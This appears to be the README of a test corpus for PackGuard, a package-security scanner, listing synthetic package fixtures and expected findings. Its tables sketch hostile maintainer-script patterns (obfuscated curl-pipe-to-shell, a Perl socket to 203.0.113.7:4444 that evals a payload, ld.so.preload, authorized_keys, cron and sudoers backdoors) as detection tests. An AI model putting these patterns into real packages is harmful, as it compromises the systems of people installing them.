<!-- SPDX-License-Identifier: GPL-3.0-or-later -->
<!-- Copyright (C) 2026 PackGuard Contributors -->

# Synthetic adversarial corpus

`corpus_builder.{hpp,cpp}` builds every fixture in memory with libarchive's
*write* API, using fixed timestamps (1700000000), `root:root` ownership and a
seeded xorshift generator. Each build therefore produces byte-identical files.
No fixture is harmful to unpack or run:

* ELF payloads are built from scratch by `build_elf()` (headers, program headers, a dynamic
  section, notes, optional section headers) and contain ASCII filler instead of machine code.
  Since Phase 4A, `minimal_elf()` is a well-formed, fully hardened x86-64 PIE (PT_INTERP,
  non-executable PT_GNU_STACK, PT_GNU_RELRO, BIND_NOW, DF_1_PIE), so the clean fixtures stay
  clean under the ELF analyzer; Phase 2 used a bare 64-byte header;
* device nodes and FIFOs are tar header entries only; nothing creates them on disk;
* the decompression bombs expand to 16 MiB.

The build runs `packguard_corpus_gen <dir>`, which writes the files below into
`<build>/tests/corpus-fixtures/`. The CLI tests use them. The Catch2 tests call
`standard_corpus()` directly.

| Fixture | Content | Expected result |
|---|---|---|
| `clean.deb`, `clean-zstd.deb`, `clean-gzip.deb` | ELF in `usr/bin`, relative symlink, docs, an example script under `usr/share/doc` | no findings, exit 0 |
| `zipslip.deb` / `.pkg.tar.zst` | `../../etc/cron.d/…`, absolute `/etc/…`, symlink `usr/lib/evil -> ../../../../etc`, then `usr/lib/evil/passwd` written through it | `CONT-ZIPSLIP-001` ×4, exit 30 |
| `shadow.deb` / `.pkg.tar.zst` | `./usr/bin/tool` followed by `usr/bin/tool` with different content | `CONT-SHADOW-001`, exit 30 |
| `device.deb` / `.pkg.tar.zst` | character device 1:3, FIFO, hardlink to `etc/shadow` that is not in the archive | `CONT-DEV-001` ×3, exit 30 |
| `disguised-elf.deb` / `.pkg.tar.zst` | ELF named `usr/share/hello/readme.txt` | `CONT-MAGIC-001` (high), exit 20 |
| `polyglot.deb` | ELF in `usr/share/icons/`, PNG with an embedded ELF header | `CONT-POLYGLOT-001` ×2, exit 20 |
| `bomb.deb` (gzip) / `bomb.pkg.tar.zst` | 16 KiB random + 16 MiB zeros (≈1000:1) | `CONT-BOMB-001`, exit 2 |
| `postinst.deb`, `install.pkg.tar.zst` | clean payload plus a trivial maintainer script / `.INSTALL` | analysed, no findings, exit 0 (Phase 2: coverage gate) |
| `mislabeled.pkg.tar.zst` | xz-compressed package named `.zst` | `CONT-MAGIC-001` on the file name, exit 20 |
| `clean.pkg.tar.zst`, `.xz`, `.gz`, `.pkg.tar` | clean payload in every supported codec | exit 0 |
| `elf-named.deb` | bare ELF header named `.deb` | `container_malformed` (CONT-MAGIC-001), exit 2 |
| `pkgbuild-clean/` | PKGBUILD + text patch | no findings, exit 0 (Phase 2: coverage gate) |
| `pkgbuild-escape/` | `fix.patch -> /etc/shadow` | `CONT-ZIPSLIP-001`, exit 30 (Phase 2: coverage gate) |
| `pkgbuild-disguised/` | `fix.patch` is an ELF | `CONT-MAGIC-001`, exit 20 |
| `pkgbuild-symlinked/` | `PKGBUILD` is a symlink | `container_malformed`, exit 2 |

Phase 3 script fixtures (the scripts live in `corpus::scripts`, so unit tests
analyse exactly the same text):

| Fixture | Script | Expected result |
|---|---|---|
| `postinst-benign.deb` | debhelper-generated `postinst` sections: `deb-systemd-helper`, `systemctl daemon-reload`, `deb-systemd-invoke`, `ldconfig`, `update-mime-database`; plus `adduser`, `install -d`, `dpkg-maintscript-helper`, `update-alternatives`; ships the unit it enables | no findings, exit 0 |
| `install-benign.pkg.tar.zst` | `.INSTALL` with `systemd-sysusers`, `systemd-tmpfiles`, cache updates | exit 0 |
| `pkgbuild-benign/` | `sha256sums`/`b2sums`/`validpgpkeys`, `prepare()`/`build()`/`check()`/`package()` | no findings, exit 0 |
| `postinst-varsplit.deb` | `c=cu; r=rl; $c$r -fsSL … \| b""a""s""h` | `AST-NET-001` critical, exit 30 |
| `postinst-ansic.deb` | `$'\x63\x75\x72\x6c'` download to `/tmp/.p`, then `sh /tmp/.p` | `AST-NET-001` critical, exit 30 |
| `postinst-base64.deb` | `echo <base64> \| base64 -d \| sh` (payload: `curl … \| sh`) | `AST-OBF-001` + `AST-NET-001` critical, exit 30 |
| `postinst-bidi.deb` | Trojan Source: U+202E, U+2066, U+2069 in a comparison | `AST-UNI-001` at 3:30, exit 30 |
| `postinst-preload.deb` | `echo /usr/lib/… >> /etc/ld.so.preload` | `AST-PERSIST-001`, exit 30; exit 0 with `policy-allow-preload.toml` (allowlist pinned to the postinst member digest) |
| `postinst-sshkey.deb` | key appended to `~/.ssh/authorized_keys` (root's home in a maintainer script) | `AST-PERSIST-009`, exit 30 |
| `install-cron.pkg.tar.zst` | `.INSTALL` writes `/etc/cron.d/…` | `AST-PERSIST-003`, exit 20 |
| `pkgbuild-curl/` | `"c"url -fsSL "$u" -o "$srcdir/stage2"` inside `build()` | `AST-NET-001` high, exit 20 |
| `postinst-perl.deb` | Perl maintainer script whose code is hidden in `eval pack('H*', …)` (Phase 3: any Perl script) | `PERL-OBF-001` and coverage gate, exit 2 |
| `install-symlink.pkg.tar.zst` | `.INSTALL` is a symlink | coverage gate, exit 2 |
| `pkgbuild-unparsable/` | unterminated `if` | coverage gate, exit 2 |

## Phase 4B fixtures (Perl maintainer scripts)

The scripts come from `corpus::scripts::perl_*`, so unit tests and the sandboxed corpus see identical bytes.

| Fixture | Content | Expected result |
|---|---|---|
| `config-perl.deb` | debconf `config` state machine (`Debconf::Client::ConfModule`, `input`/`go`/`get`/`set`/`fset`/`metaget`) and a Perl `postinst` writing its own `/etc/packguard-fixture/port.conf`, `File::Copy`, `File::Path`, `system('ldconfig')` | analysed by the Perl analyzer, no findings, exit 0 |
| `postinst-perl-socket.deb` | `IO::Socket::INET` to 203.0.113.7:4444, reads a payload, `eval $payload` | `PERL-NET-001` + `PERL-EXEC-001` critical, exit 30 |
| `postinst-perl-preload.deb` | `open(my $fh, '>>', $preload)` with `$preload = '/etc/ld.so.preload'` | `AST-PERSIST-001` at 8:5, exit 30; exit 0 with `policy-allow-perl-preload.toml` (pinned to the postinst member digest) |
| `postinst-perl-curl.deb` | `system("curl -fsSL $url \| sh")` | `AST-NET-001` critical, exit 30 |
| `postinst-perl-bidi.deb` | Trojan Source inside a string of an otherwise analysable script | `AST-UNI-001` at 4:21, exit 30 |
| `postinst-perl-filter.deb` | `use Filter::cpp;` | coverage gate ("Filter::cpp"), exit 2 |

## Phase 4A fixtures

| Fixture | Content | Expected result |
|---|---|---|
| `elf-execstack.deb` | `usr/bin/hello` with an RWX `PT_GNU_STACK` | `ELF-HARD-001` medium, exit 10 |
| `elf-wx.deb` | RWX code segment (low-entropy filler) | `ELF-HARD-001` medium, exit 10 |
| `elf-rpath.deb` | `DT_RUNPATH /tmp/lib:$ORIGIN/../lib` | `ELF-HARD-002` high (only `/tmp/lib`), exit 20 |
| `elf-nopie.deb` | dynamic `ET_EXEC`, partial RELRO | `ELF-HARD-003` low (weight 0.2), exit 0, verdict allow |
| `elf-upx.deb` | `UPX!` l_info + PackHeader, 64 KiB random RWX segment | `ELF-PACK-001` high + `ELF-HARD-001`, exit 20 |
| `elf-truncated.deb` | hardened PIE with its last 100 bytes cut | `ELF-MALFORM-001` high, exit 20 |
| `elf-go.deb` | static `ET_EXEC` with a Go build-id note | no findings, exit 0 |
| `elf-library.deb` | shared object with `DT_SONAME` | no findings, exit 0 |
| `setuid.deb` | hardened PIE, mode 4755 | `FS-PERM-001` high, exit 20 |
| `setuid-weak.deb` | non-PIE executable, mode 4755 | `FS-PERM-001` critical + `ELF-HARD-003` medium, exit 30 |
| `setgid-static-group.deb` | mode 2755, gid 42 (shadow) | `FS-PERM-001` high, no `FS-PERM-003`, exit 20 |
| `world-writable.deb` | a 0666 file, a 0777 directory (a 1777 one is fine) | `FS-PERM-002` ×2, exit 20 |
| `owner.deb` | executable owned by 1000:1000 | `FS-PERM-003` high, exit 20 |
| `preload.deb` | `/etc/ld.so.preload` | `FS-PATH-001` critical, exit 30 |
| `sudoers.deb` | `/etc/sudoers.d/packguard-fixture` with `NOPASSWD: ALL` | `FS-PATH-001` critical, exit 30 |
| `cron-backdoor.deb` | `/etc/cron.d/system-update` piping `curl` into `sh` | `FS-PATH-001` critical, exit 30 |
| `cron-own.deb` | `/etc/cron.d/packguard-fixture` running the package's `/usr/bin/hello` | no findings, exit 0 |
| `ssh-key.deb` | `/root/.ssh/authorized_keys` | `FS-PATH-001` critical, exit 30 |
| `takeover.deb` | `Replaces: sudo`, `Provides: openssh-server`, `Conflicts: dpkg (>= 1.0)` (plus historical `<<` relations, ignored) | `SUP-META-001` ×3, exit 20 |
| `family.deb` | package `sudo-ldap` replacing/providing/conflicting with `sudo`, shipping a sudoers.d README | no findings, exit 0 (written by `family_fixture()`) |
| `capability.pkg.tar.zst` | `usr/bin/hello` with `cap_setgid,cap_setuid=ep` (pax `SCHILY.xattr` and `LIBARCHIVE.xattr`) | `FS-CAP-001` critical, exit 30 |
| `capability-netraw.pkg.tar.zst` | `usr/bin/ping` with `cap_net_raw=ep` | `FS-CAP-001` high, exit 20 |
| `pacman-hook.pkg.tar.zst` | `/etc/pacman.d/hooks/zz-packguard.hook` | `FS-PATH-001` high, exit 20 |
| `takeover.pkg.tar.zst` | `.PKGINFO` `provides = glibc=2.40`, `replaces = pacman` (`conflict = systemd<200` ignored) | `SUP-META-001` ×2, exit 20 |
| `pkgbuild-insecure-source/` | http + `SKIP`, raw IP, `bit.ly`, https + `SKIP`; a signed tarball, a VCS source and a local patch are fine | `SUP-SRC-001` ×4, exit 20 |
| `pkgbuild-takeover/` | `provides=('sudo')`, `replaces=('sudo')`, `conflicts=('bash<5.0' 'glibc')` | `SUP-META-001` ×3, exit 20 |

`policy-allow-execstack.toml` pins `ELF-HARD-001` to the SHA-256 of the binary inside
`elf-execstack.deb`, so that scan exits 0 with the finding listed as suppressed.

### False-positive sweeps

`packguard_script_probe` (built with the tests, never installed) runs the
script analyzer **without the sandbox** over script files, so only run it on
trusted input such as your own system's scripts:

```sh
./build/tests/packguard_script_probe deb /var/lib/dpkg/info/*.{preinst,postinst,prerm,postrm,config}
# Phase 4B: maintainer scripts whose #! line names perl go to the Perl analyzer
# ("[perl]" in the output), exactly as Worker B dispatches them.
./build/tests/packguard_script_probe pkgbuild path/to/PKGBUILD...
./build/tests/packguard_script_probe install path/to/*.install
```

It prints `ANALYZED` or `UNANALYZABLE <reason>` per file and every finding.

`packguard_elf_probe` does the same for the ELF analyzer. It uses each file's absolute path
as its install path, so firmware, debug-info and `$ORIGIN` handling behave as for a packaged
file:

```sh
find /usr/bin /usr/sbin /usr/lib /usr/libexec /lib/firmware -type f -size +0 \
  | xargs ./build/tests/packguard_elf_probe --arch amd64 --quiet
```

To regenerate the corpus by hand:

```sh
cmake --build build --target packguard_corpus_gen
./build/tests/packguard_corpus_gen /tmp/packguard-corpus
```

The same files make a good seed corpus for `fuzz_archive_ingestion`.

## Phase 4C: version-upgrade pairs (`packguard diff`)

`upgrade_corpus()` builds the pairs below; `packguard_corpus_gen` writes them next to the
standard corpus. They are kept out of `standard_corpus()` because `upgrade-renamed-v2.deb`
deliberately renames the package. Every v1 is version `1.0-1`, every v2 `2.0-1`. The CLI tests
run `packguard diff <old> <new>`; `tests/integration/test_diff.cpp` runs the same pairs
through the pipeline with real sandboxed workers.

| Old | New | Change | Expected result |
|---|---|---|---|
| `upgrade-clean-v1.deb` | `upgrade-clean-v2.deb` | rebuilt hardened binary, README, changelog, `Depends` change, benign postinst change | no finding, exit 0 |
| `upgrade-clean-v1.deb` | `upgrade-download-v2.deb` | postinst downloads with `wget` and runs the file | `AST-NET-001` critical added, exit 30 |
| `upgrade-clean-v1.deb` | `upgrade-setuid-v2.deb` | the hardened binary becomes setuid root | `FS-PERM-001` added, privilege gained, exit 20 |
| `upgrade-clean-v1.deb` | `upgrade-execstack-v2.deb` | the binary gets an executable stack | `DIFF-ELF-001` (NX lost) and `ELF-HARD-001` added, exit 20 |
| `upgrade-clean-v1.deb` | `upgrade-nopie-v2.deb` | the binary becomes ET_EXEC (partial RELRO) | `DIFF-ELF-001` (PIE lost), exit 20 |
| `upgrade-unchanged-v1.deb` | `upgrade-unchanged-v2.deb` | both: an executable-stack binary (rebuilt) and a postinst `curl` download (two lines lower in v2) | `ELF-HARD-001` and `AST-NET-001` unchanged, exit 0 |
| `upgrade-unchanged-v1.deb` | `upgrade-escalated-v2.deb` | the executable-stack binary becomes setuid root | `ELF-HARD-001` escalated (medium → high), `FS-PERM-001` critical added, exit 30 |
| `upgrade-unchanged-v1.deb` | `upgrade-clean-v2.deb` | both findings fixed | resolved ×2, exit 0 |
| `upgrade-clean-v1.deb` | `upgrade-python-v2.deb` | postinst rewritten in Python | coverage gap in the candidate, exit 2 |
| `upgrade-clean-v1.deb` | `upgrade-perl-v2.deb` | postinst rewritten in (clean) Perl | `DIFF-SCRIPT-001` low (interpreter changed), exit 0 |
| `upgrade-clean-v1.deb` | `upgrade-persistence-v2.deb` | own cron job, own systemd unit, a `profile.d` script (all silent in a scan) | `DIFF-PERSIST-001` low ×2 and medium, exit 10 |
| `upgrade-clean-v1.deb` | `upgrade-renamed-v2.deb` | package `packguard-other` | `DIFF-META-001`, exit 10 |
| `upgrade-clean-v2.deb` | `upgrade-clean-v1.deb` | a downgrade | `DIFF-META-002`, exit 10 |
| `upgrade-clean-v1.pkg.tar.zst` | `upgrade-install-v2.pkg.tar.zst` | `.INSTALL` writing `/etc/cron.d`, a world-writable state directory | `AST-PERSIST-003`, `FS-PERM-002` added, exit 20 |

`policy-allow-diff-elf.toml` pins `DIFF-ELF-001` to the SHA-256 of the executable-stack binary
of `upgrade-execstack-v2.deb`; with it that diff exits 10 (the `ELF-HARD-001` finding still counts).


## Phase 5A: package-manager hook fixtures (`hook/`)

`hook_corpus()` builds them and `packguard_corpus_gen` writes them under `hook/`, with the
directory layout the hooks expect. The CLI tests (`cli.hook.*`) feed APT and pacman
transactions that name these files on stdin; `tests/integration/test_hooks.cpp` runs the same
files through `Pipeline::scan_upgrade()`.

| Path | Content | Used for |
|---|---|---|
| `hook/apt-cache/packguard-fixture_1.0-1_amd64.deb` | `upgrade-unchanged-v1.deb` under APT's archive name | installed baseline: the upgrade to `upgrade-unchanged-v2.deb` proceeds (2 pre-existing findings), to `upgrade-escalated-v2.deb` is blocked |
| `hook/apt-cache/packguard-epoch_1%3a1.0-1_amd64.deb`, `hook/candidates/packguard-epoch_1%3a2.0-1_amd64.deb` | the same pair as package `packguard-epoch`, versions `1:1.0-1` / `1:2.0-1` | epochs stored as `%3a` |
| `hook/apt-cache-mismatch/packguard-fixture_1.0-1_amd64.deb` | right name, but `Version: 9.9-1` | a baseline that is not the installed version: full scan |
| `hook/apt-cache-insecure/packguard-fixture_1.0-1_amd64.deb` | the right file, mode 0664 | an untrusted baseline: full scan |
| `hook/empty-cache/` | nothing | a missing baseline: full scan |
| `hook/pacman-cache/packguard-fixture-{1.0-1,2.0-1}-x86_64.pkg.tar.zst` | `upgrade-clean-v1` / `upgrade-install-v2` | a name resolved from the cache, compared with the installed 1.0-1: blocked |
| `hook/pacman-db/local/packguard-fixture-1.0-1/` | a local database entry | the installed version |
| `hook/pacman-local/packguard-fixture-3.0-1-x86_64.pkg.tar.zst` | a clean local build | `pacman -U` (through the test tool `fake-pacman/pacman`): the file on pacman's command line is analysed, not the cached 2.0-1 |
| `hook/pacman-local/packguard-fixture-4.0-1-x86_64.pkg.tar.zst` | contains package `packguard-other` | a file name that lies about its package: exit 2 |

`allowlist-setuid.toml` is a standalone allowlist file (`schema_version = 1`) that pins
`FS-PERM-001` to the setuid binary of `setuid.deb`.
